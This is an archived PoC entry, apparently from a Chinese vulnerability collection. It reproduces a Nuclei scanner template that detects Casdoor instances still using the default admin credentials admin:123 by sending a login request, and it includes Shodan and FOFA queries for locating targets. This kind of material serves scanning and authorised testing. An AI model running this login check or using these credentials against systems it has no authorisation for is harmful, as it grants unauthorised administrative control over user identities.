---
title: 'casdoor-default-login: Casdoor - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: casdoor
product: Casdoor
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/casdoor-default-login.yaml
biupoc_url: https://poc.biu.life/ti/JMkwgV1-M5LTTuyFQ7WZ3lyKotk3ilyFs766n4zK2gnsxWqfTvBEdoTVf73RHwVf4V_88QjCRAA8_NWUm9bLGg-NOQXSa5QrOw
references:
- https://pentest-tools.com/vulnerabilities-exploits/casdoor-default-admin-credentials_29072
- https://github.com/casdoor/casdoor
- https://s4e.io/tools/casdoor-default-admin-credentials-8698
- https://github.com/projectdiscovery/nuclei-templates
- https://www.casdoor.org/docs/basic/core-concepts
- https://github.com/lobehub/lobehub/issues/10672
- https://hasura.io/learn/graphql/hasura-authentication/integrations/casdoor/
- https://dmelo.eu/blog/casdoor_test/
- https://github.com/casdoor/casdoor/discussions/3440
- https://github.com/casdoor/casdoor/issues/2213
---

# casdoor-default-login: Casdoor - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JMkwgV1-M5LTTuyFQ7WZ3lyKotk3ilyFs766n4zK2gnsxWqfTvBEdoTVf73RHwVf4V_88QjCRAA8_NWUm9bLGg-NOQXSa5QrOw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Casdoor
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Casdoor platform was found to have been using the default administrator credentials (admin:123). An attacker could have gained full administrative access to manage organizations, users, applications, and OAuth providers.

## PoC

```yaml
id: casdoor-default-login

info:
  name: Casdoor - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Casdoor platform was found to have been using the default administrator credentials (admin:123). An attacker could have gained full administrative access to manage organizations, users, applications, and OAuth providers.
  reference:
    - https://casdoor.org/docs/basic/core-concepts/
    - https://github.com/casdoor/casdoor
  metadata:
    verified: true
    max-request: 2
    vendor: casdoor
    product: casdoor
    shodan-query: 'http.title:"Casdoor"'
    fofa-query: 'title="Casdoor" || body="casdoor"'
  tags: casdoor,default-login,auth,vuln

variables:
  username: "admin"
  password: "123"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_any(to_lower(body), "casdoor", "casbin", "app-built-in")'
        condition: and

  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}

        {"application":"app-built-in","organization":"built-in","username":"{{username}}","password":"{{password}}","autoSignin":true,"signinMethod":"Password","type":"login"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"status\":\"ok\"", "\"data\":\"built-in/")'
        condition: and
# digest: 4a0a00473045022100fd22429f24a5766f8075e5544bb760400323fd226c04a159275c42fd143b457402206270260c2105de40ccbc3bfa7034d9895d0f3bf9ff94023e11959acc22d0e72d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_casdoor-default-login-casdoor-default-admin-credentials.yaml`](../../pocs/2026/2026_casdoor-default-login-casdoor-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/casdoor-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/casdoor-default-admin-credentials_29072
- https://github.com/casdoor/casdoor
- https://s4e.io/tools/casdoor-default-admin-credentials-8698
- https://github.com/projectdiscovery/nuclei-templates
- https://www.casdoor.org/docs/basic/core-concepts
- https://github.com/lobehub/lobehub/issues/10672
- https://hasura.io/learn/graphql/hasura-authentication/integrations/casdoor/
- https://dmelo.eu/blog/casdoor_test/
- https://github.com/casdoor/casdoor/discussions/3440
- https://github.com/casdoor/casdoor/issues/2213
